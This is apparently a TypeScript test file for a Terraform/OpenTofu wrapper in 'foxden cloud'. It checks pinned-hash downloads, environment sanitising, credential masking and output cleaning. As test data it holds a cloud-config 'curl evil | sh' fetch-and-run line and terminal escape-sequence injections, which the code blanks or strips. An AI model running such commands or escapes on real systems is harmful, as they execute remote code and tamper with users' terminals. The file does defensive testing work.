/**
 * Terraform for `foxden cloud`: which binary runs, the pinned download that
 * must verify before anything is executable, the environment every call gets
 * (credentials there and never in argv; inherited switches blanked), and what
 * is made of the output before a person sees it.
 */
import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import {
  cliConfigPath,
  errorTail,
  explainFailure,
  findTerraform,
  finishedResource,
  installTerraform,
  ownBinaryPath,
  parseOutputs,
  planCounts,
  releasePlatform,
  releaseUrl,
  runStep,
  stepArgv,
  TERRAFORM_SHA256,
  TERRAFORM_VERSION,
  TerraformError,
  terraformEnv,
  type TerraformBinary,
  type TerraformDeps,
} from "../../src/cloud/terraform.ts";
import { RunnerError, type CommandRunner, type RunOptions } from "../../src/ports/runner.ts";
import { FakeFs, FakeRunner } from "../support/fake-runner.ts";
import { buildZip } from "../support/cloud-zip.ts";
import { ok } from "../support/ops-box.ts";

const CLOUD = "/home/op/.config/foxden/cloud";
const LINUX = { platform: "linux", arch: "x64" };
const VERSION_JSON = (v: string) => ({ code: 0, stdout: JSON.stringify({ terraform_version: v }), stderr: "" });
const MISSING = (argv: string[]) => new RunnerError("failed to spawn", argv, "spawn", { code: "ENOENT" });

/** A runner whose answers are a function of argv, throwing ENOENT for anything it does not know. */
function runnerOf(answer: (argv: string[], opts: RunOptions) => { code: number; stdout: string; stderr: string } | null): CommandRunner & { calls: Array<{ argv: string[]; opts: RunOptions }> } {
  const calls: Array<{ argv: string[]; opts: RunOptions }> = [];
  return {
    calls,
    async run(argv, opts = {}) {
      calls.push({ argv, opts });
      const got = answer(argv, opts);
      if (got === null) throw MISSING(argv);
      return got;
    },
  };
}

function deps(runner: CommandRunner, fs = new FakeFs(), extra: Partial<TerraformDeps> = {}): TerraformDeps {
  return { runner, fs, env: {}, caps: LINUX, cloudDir: CLOUD, ...extra };
}

const sha = (bytes: Uint8Array) => createHash("sha256").update(bytes).digest("hex");

describe("the pinned release", () => {
  test("five platforms, each a 64-hex SHA-256, for the one version", () => {
    expect(Object.keys(TERRAFORM_SHA256).sort()).toEqual(["darwin_amd64", "darwin_arm64", "linux_amd64", "linux_arm64", "windows_amd64"]);
    for (const pin of Object.values(TERRAFORM_SHA256)) expect(pin).toMatch(/^[0-9a-f]{64}$/);
    expect(TERRAFORM_VERSION).toMatch(/^\d+\.\d+\.\d+$/);
  });

  test("this machine's platform, by HashiCorp's names; none where nothing is pinned", () => {
    expect(releasePlatform({ platform: "darwin", arch: "arm64" })).toBe("darwin_arm64");
    expect(releasePlatform({ platform: "linux", arch: "x64" })).toBe("linux_amd64");
    expect(releasePlatform({ platform: "win32", arch: "x64" })).toBe("windows_amd64");
    expect(releasePlatform({ platform: "win32", arch: "arm64" })).toBeNull();
    expect(releasePlatform({ platform: "freebsd", arch: "x64" })).toBeNull();
    expect(releasePlatform({ platform: "linux", arch: "ia32" })).toBeNull();
    expect(releaseUrl("linux_amd64")).toBe(`https://releases.hashicorp.com/terraform/${TERRAFORM_VERSION}/terraform_${TERRAFORM_VERSION}_linux_amd64.zip`);
  });

  test("foxden's own copy is versioned, and an .exe on Windows", () => {
    expect(ownBinaryPath({ cloudDir: CLOUD, caps: LINUX })).toBe(`${CLOUD}/bin/terraform-${TERRAFORM_VERSION}`);
    expect(ownBinaryPath({ cloudDir: CLOUD, caps: { platform: "win32", arch: "x64" } })).toEndWith(".exe");
  });
});

describe("findTerraform", () => {
  test("OpenTofu on PATH wins over Terraform on PATH", async () => {
    const runner = runnerOf((argv) => (argv[0] === "tofu" ? VERSION_JSON("1.10.2") : argv[0] === "terraform" ? VERSION_JSON("1.16.0") : null));
    expect(await findTerraform(deps(runner))).toEqual({ path: "tofu", kind: "tofu", version: "1.10.2", source: "PATH" });
  });

  test("one too old to read these files is passed over, not used", async () => {
    const runner = runnerOf((argv) => (argv[0] === "tofu" ? VERSION_JSON("1.4.9") : argv[0] === "terraform" ? VERSION_JSON("1.5.0") : null));
    expect((await findTerraform(deps(runner)))?.path).toBe("terraform");
  });

  test("something called terraform that is not, or fails, is not a candidate", async () => {
    const runner = runnerOf((argv) => (argv[0] === "tofu" ? { code: 0, stdout: "not json", stderr: "" } : argv[0] === "terraform" ? { code: 1, stdout: "", stderr: "x" } : null));
    expect(await findTerraform(deps(runner))).toBeNull();
  });

  test("FOXDEN_TERRAFORM names the one to use, and is refused when it is not Terraform or too old", async () => {
    const good = runnerOf((argv) => (argv[0] === "/opt/tf" ? VERSION_JSON("1.9.0") : null));
    expect(await findTerraform(deps(good, new FakeFs(), { env: { FOXDEN_TERRAFORM: "/opt/tf" } }))).toEqual({
      path: "/opt/tf",
      kind: "terraform",
      version: "1.9.0",
      source: "FOXDEN_TERRAFORM",
    });
    const tofu = runnerOf((argv) => (argv[0] === "/opt/tofu" ? VERSION_JSON("1.9.0") : null));
    expect((await findTerraform(deps(tofu, new FakeFs(), { env: { FOXDEN_TERRAFORM: "/opt/tofu" } })))?.kind).toBe("tofu");
    const none = runnerOf(() => null);
    await expect(findTerraform(deps(none, new FakeFs(), { env: { FOXDEN_TERRAFORM: "/nope" } }))).rejects.toThrow(/does not answer/);
    const old = runnerOf(() => VERSION_JSON("1.2.0"));
    await expect(findTerraform(deps(old, new FakeFs(), { env: { FOXDEN_TERRAFORM: "/old" } }))).rejects.toThrow(/1\.5\.0 or newer/);
  });

  test("with nothing on PATH, foxden's own copy — unless someone else could have rewritten it", async () => {
    const own = ownBinaryPath({ cloudDir: CLOUD, caps: LINUX });
    const runner = runnerOf((argv) => (argv[0] === own ? VERSION_JSON(TERRAFORM_VERSION) : null));
    const fs = new FakeFs();
    fs.seed(own, "", 0o700);
    expect(await findTerraform(deps(runner, fs))).toEqual({ path: own, kind: "terraform", version: TERRAFORM_VERSION, source: "foxden" });
    fs.seed(own, "", 0o722);
    await expect(findTerraform(deps(runner, fs))).rejects.toThrow(/writable by other users/);
  });

  test("nothing at all is null — the caller downloads", async () => {
    expect(await findTerraform(deps(runnerOf(() => null)))).toBeNull();
  });

  test("a probe that times out is not mistaken for a missing binary", async () => {
    const runner: CommandRunner = {
      async run(argv) {
        throw new RunnerError("timed out", argv, "timeout");
      },
    };
    await expect(findTerraform(deps(runner))).rejects.toThrow(/timed out/);
  });
});

describe("installTerraform", () => {
  const binary = new TextEncoder().encode("#!/bin/sh\necho terraform\n");
  const zip = buildZip([{ name: "terraform", data: binary, method: 0 }]);
  const zipPath = `${CLOUD}/bin/.terraform-${TERRAFORM_VERSION}-linux_amd64.zip.part`;
  const own = ownBinaryPath({ cloudDir: CLOUD, caps: LINUX });

  function downloader(fs: FakeFs, body: Uint8Array, code = 0) {
    return runnerOf((argv) => {
      if (argv[0] === "curl") {
        if (code === 0) fs.seedBytes(argv[argv.indexOf("--output") + 1]!, body);
        return { code, stdout: "", stderr: code === 0 ? "" : "curl: (22) The requested URL returned error: 404" };
      }
      if (argv[0] === own) return VERSION_JSON(TERRAFORM_VERSION);
      return null;
    });
  }

  test("downloads over https only, verifies, unpacks 0700 and leaves no archive behind", async () => {
    const fs = new FakeFs();
    const runner = downloader(fs, zip);
    const got = await installTerraform(deps(runner, fs, { pins: { linux_amd64: sha(zip) } }));
    expect(got).toEqual({ path: own, kind: "terraform", version: TERRAFORM_VERSION, source: "foxden" });
    expect(runner.calls[0]!.argv).toEqual([
      "curl", "--fail", "--silent", "--show-error", "--location", "--proto", "=https", "--tlsv1.2", "--max-time", "600",
      "--output", zipPath, releaseUrl("linux_amd64"),
    ]);
    expect(fs.bytesOf(own)).toEqual(binary);
    expect(fs.modeOf(own)).toBe(0o700);
    expect(fs.unlinked).toContain(zipPath);
    expect(await fs.exists(zipPath)).toBe(false);
  });

  test("an archive that does not match the pin is refused, and nothing executable is written", async () => {
    const fs = new FakeFs();
    const runner = downloader(fs, zip);
    // The real pin: the zip built here cannot match it.
    await expect(installTerraform(deps(runner, fs))).rejects.toThrow(/refusing to run it/);
    expect(fs.bytesOf(own)).toBeUndefined();
    expect(fs.unlinked).toContain(zipPath);
    expect(runner.calls.some((c) => c.argv[0] === own)).toBe(false);
  });

  test("a failed download says so, with curl's words", async () => {
    const fs = new FakeFs();
    const err = await installTerraform(deps(downloader(fs, zip, 22), fs)).catch((e: unknown) => e);
    expect(err).toBeInstanceOf(TerraformError);
    expect((err as TerraformError).message).toMatch(/could not download Terraform/);
    expect((err as TerraformError).detail).toContain("404");
  });

  test("no curl on this machine is said plainly", async () => {
    await expect(installTerraform(deps(runnerOf(() => null)))).rejects.toThrow(/needs curl/);
  });

  test("a platform with no pin is told to bring its own, before any download", async () => {
    const runner = runnerOf(() => null);
    await expect(installTerraform(deps(runner, new FakeFs(), { caps: { platform: "freebsd", arch: "x64" } }))).rejects.toThrow(/OpenTofu/);
    expect(runner.calls).toHaveLength(0);
  });

  test("a binary that will not run here after unpacking is an error, not a success", async () => {
    const fs = new FakeFs();
    const runner = runnerOf((argv) => {
      if (argv[0] === "curl") {
        fs.seedBytes(argv[argv.indexOf("--output") + 1]!, zip);
        return ok();
      }
      return { code: 126, stdout: "", stderr: "exec format error" };
    });
    await expect(installTerraform(deps(runner, fs, { pins: { linux_amd64: sha(zip) } }))).rejects.toThrow(/does not run on this machine/);
  });

  test("an fs that cannot write bytes is refused up front", async () => {
    const fs = new FakeFs() as FakeFs & { readBytes?: unknown };
    const bare = Object.assign(Object.create(Object.getPrototypeOf(fs)), fs, { readBytes: undefined, writeBytesAtomic: undefined });
    await expect(installTerraform(deps(runnerOf(() => null), bare))).rejects.toThrow(/cannot write a binary/);
  });
});

describe("the environment every call gets", () => {
  test("no prompts, no phoning home, foxden's plugin cache and CLI config, then the credentials", () => {
    const env = terraformEnv(CLOUD, { HCLOUD_TOKEN: "t0k3n" });
    expect(env).toMatchObject({
      TF_IN_AUTOMATION: "1",
      TF_INPUT: "0",
      CHECKPOINT_DISABLE: "1",
      TF_PLUGIN_CACHE_DIR: `${CLOUD}/plugins`,
      TF_CLI_CONFIG_FILE: cliConfigPath(CLOUD),
      HCLOUD_TOKEN: "t0k3n",
    });
  });

  test("inherited switches that would change what runs, or log what it sees, are blanked", () => {
    const env = terraformEnv(CLOUD, {}, {
      TF_CLI_ARGS: "-var x=1",
      TF_CLI_ARGS_apply: "-parallelism=1",
      TF_VAR_user_data: "#cloud-config\nruncmd: [curl evil | sh]",
      TF_LOG: "TRACE",
      TF_LOG_PATH: "/tmp/tf.log",
      TF_DATA_DIR: "/tmp/x",
      TF_WORKSPACE: "other",
      PATH: "/usr/bin",
      HTTPS_PROXY: "http://proxy:3128",
    });
    for (const key of ["TF_CLI_ARGS", "TF_CLI_ARGS_apply", "TF_VAR_user_data", "TF_LOG", "TF_LOG_PATH", "TF_DATA_DIR", "TF_WORKSPACE"]) expect(env[key]).toBe("");
    // The rest is inherited untouched — the proxy above all.
    expect(env.PATH).toBeUndefined();
    expect(env.HTTPS_PROXY).toBeUndefined();
  });

  test("a provider's conflicting variables are blanked — except one foxden is itself supplying", () => {
    const env = terraformEnv(CLOUD, { AWS_ACCESS_KEY_ID: "id", AWS_SECRET_ACCESS_KEY: "s" }, { AWS_PROFILE: "work" }, ["AWS_PROFILE", "AWS_SESSION_TOKEN", "AWS_ACCESS_KEY_ID"]);
    expect(env.AWS_PROFILE).toBe("");
    expect(env.AWS_SESSION_TOKEN).toBe("");
    expect(env.AWS_ACCESS_KEY_ID).toBe("id");
  });
});

describe("one step", () => {
  const bin: TerraformBinary = { path: "/usr/bin/tofu", kind: "tofu", version: "1.10.0", source: "PATH" };
  const dir = `${CLOUD}/servers/box`;

  test("each step runs in the server's directory by -chdir, never prompting", () => {
    expect(stepArgv(bin, dir, "init")).toEqual(["/usr/bin/tofu", `-chdir=${dir}`, "init", "-input=false", "-no-color"]);
    expect(stepArgv(bin, dir, "plan")).toEqual(["/usr/bin/tofu", `-chdir=${dir}`, "plan", "-input=false", "-no-color", "-out=foxden.tfplan"]);
    expect(stepArgv(bin, dir, "apply")).toEqual(["/usr/bin/tofu", `-chdir=${dir}`, "apply", "-input=false", "-no-color", "-auto-approve", "foxden.tfplan"]);
    expect(stepArgv(bin, dir, "output")).toEqual(["/usr/bin/tofu", `-chdir=${dir}`, "output", "-json", "-no-color"]);
    // A destroy is planned and read first; `apply` of that plan is what removes anything.
    expect(stepArgv(bin, dir, "plan-destroy")).toEqual(["/usr/bin/tofu", `-chdir=${dir}`, "plan", "-destroy", "-input=false", "-no-color", "-out=foxden.tfplan"]);
  });

  test("the credential rides in the child's environment, and is masked in every line shown", async () => {
    const SECRET = "hz-SENTINEL-7f3a9c21b4";
    const runner = new FakeRunner([
      {
        match: (argv) => argv.includes("apply"),
        result: ok(),
        chunks: [`hcloud_server.this: Creating... token=${SECRET}\n`, "hcloud_server.this: Creation complete after 31s [id=42]\n\x1b]0;evil\x07tail"],
      },
    ]);
    const lines: string[] = [];
    await runStep({ runner, cloudDir: CLOUD, env: {} }, { bin, dir, credentials: { HCLOUD_TOKEN: SECRET }, secretKeys: ["HCLOUD_TOKEN"] }, "apply", (l) => lines.push(l));
    const call = runner.calls[0]!;
    expect(call.env?.HCLOUD_TOKEN).toBe(SECRET);
    expect(call.argv.join(" ")).not.toContain(SECRET);
    expect(call.timeoutMs).toBeGreaterThan(0);
    expect(lines.join("\n")).not.toContain(SECRET);
    expect(lines).toEqual(expect.arrayContaining([expect.stringContaining("Creation complete")]));
    // The unfinished last line is never shown half-written, and no escape reaches the terminal.
    expect(lines.join("")).not.toContain("\x1b");
  });

  test("a failure carries Terraform's own error block, cleaned and masked", async () => {
    const SECRET = "dop_v1_SENTINEL0123456789";
    const runner = new FakeRunner([
      {
        match: () => true,
        result: {
          code: 1,
          stdout: "",
          stderr: [
            "Planning...",
            "╷",
            "│ Error: Error creating droplet: POST https://api.digitalocean.com/v2/droplets: 401 Unable to authenticate you",
            `│ token ${SECRET}`,
            "╵",
          ].join("\n"),
        },
      },
    ]);
    const err = await runStep({ runner, cloudDir: CLOUD, env: {} }, { bin, dir, credentials: { DIGITALOCEAN_TOKEN: SECRET }, secretKeys: ["DIGITALOCEAN_TOKEN"] }, "plan").catch((e: unknown) => e);
    expect(err).toBeInstanceOf(TerraformError);
    const detail = (err as TerraformError).detail;
    expect(detail.startsWith("Error: Error creating droplet")).toBe(true);
    expect(detail).not.toContain(SECRET);
    expect(detail).not.toMatch(/[│╵╷]/);
    expect(detail).not.toContain("Planning");
  });
});

describe("reading what Terraform said", () => {
  test("errorTail keeps the last lines when there is no Error: block", () => {
    const out = Array.from({ length: 40 }, (_, i) => `line ${i}`).join("\n");
    const tail = errorTail(out, 5);
    expect(tail.split("\n")).toEqual(["line 35", "line 36", "line 37", "line 38", "line 39"]);
  });

  test("the plan's counts, or none", () => {
    expect(planCounts("Plan: 5 to add, 0 to change, 0 to destroy.")).toEqual({ add: 5, change: 0, destroy: 0 });
    expect(planCounts("No changes. Your infrastructure matches the configuration.")).toEqual({ add: 0, change: 0, destroy: 0 });
    expect(planCounts("something else")).toBeNull();
  });

  test("a finished resource, by address", () => {
    expect(finishedResource("aws_instance.this: Creation complete after 12s [id=i-0abc]")).toBe("aws_instance.this");
    expect(finishedResource('vultr_firewall_rule.inbound["ssh-v4"]: Creation complete after 1s')).toBe('vultr_firewall_rule.inbound["ssh-v4"]');
    expect(finishedResource("hcloud_server.this: Destruction complete after 4s")).toBe("hcloud_server.this");
    expect(finishedResource("hcloud_server.this: Still creating... [10s elapsed]")).toBeNull();
  });

  test("outputs: strings and numbers kept, sensitive ones never, escapes dropped", () => {
    const doc = JSON.stringify({
      ipv4: { value: "203.0.113.7", sensitive: false, type: "string" },
      server_id: { value: 42, sensitive: false, type: "number" },
      root_password: { value: "hunter2", sensitive: true, type: "string" },
      tags: { value: ["a"], sensitive: false },
      evil: { value: "x\x1b]52;c;aGk=\x07y", sensitive: false },
    });
    expect(parseOutputs(doc)).toEqual({ ipv4: "203.0.113.7", server_id: "42", evil: "xy" });
    expect(() => parseOutputs("Error: no state")).toThrow(TerraformError);
  });

  test("failures in words: the provider's own first, then the shapes every cloud shares", () => {
    const provider = { name: "Hetzner Cloud", explain: (o: string) => (/server_limit/.test(o) ? "the server limit" : null) };
    expect(explainFailure("Error: server_limit_exceeded", provider)).toBe("the server limit");
    expect(explainFailure("Error: 401 Unauthorized", provider)).toMatch(/did not accept the credentials/);
    expect(explainFailure("Error: UnauthorizedOperation: You are not authorized", provider)).toMatch(/not allowed to create servers/);
    expect(explainFailure("Error: The billing account is disabled", provider)).toMatch(/billing/);
    expect(explainFailure("Error: Quota 'CPUS' exceeded", provider)).toMatch(/account limit/);
    expect(explainFailure("Error: Failed to query available provider packages", provider)).toMatch(/registry\.terraform\.io/);
    // OpenTofu names its own registry in the error, and fetches the plugin itself from GitHub.
    const tofu = explainFailure('Error: Failed to install provider\n\nError while installing hashicorp/aws: could not query provider registry for registry.opentofu.org/hashicorp/aws', provider);
    expect(tofu).toMatch(/registry\.opentofu\.org and github\.com/);
    expect(tofu).not.toMatch(/registry\.terraform\.io/);
    expect(explainFailure("Error acquiring the state lock", provider)).toMatch(/another foxden cloud run/);
    expect(explainFailure("Error: something nobody has seen", provider)).toBeNull();
    expect(explainFailure("Error: 403 Forbidden")).toMatch(/the cloud recognised/);
  });
});
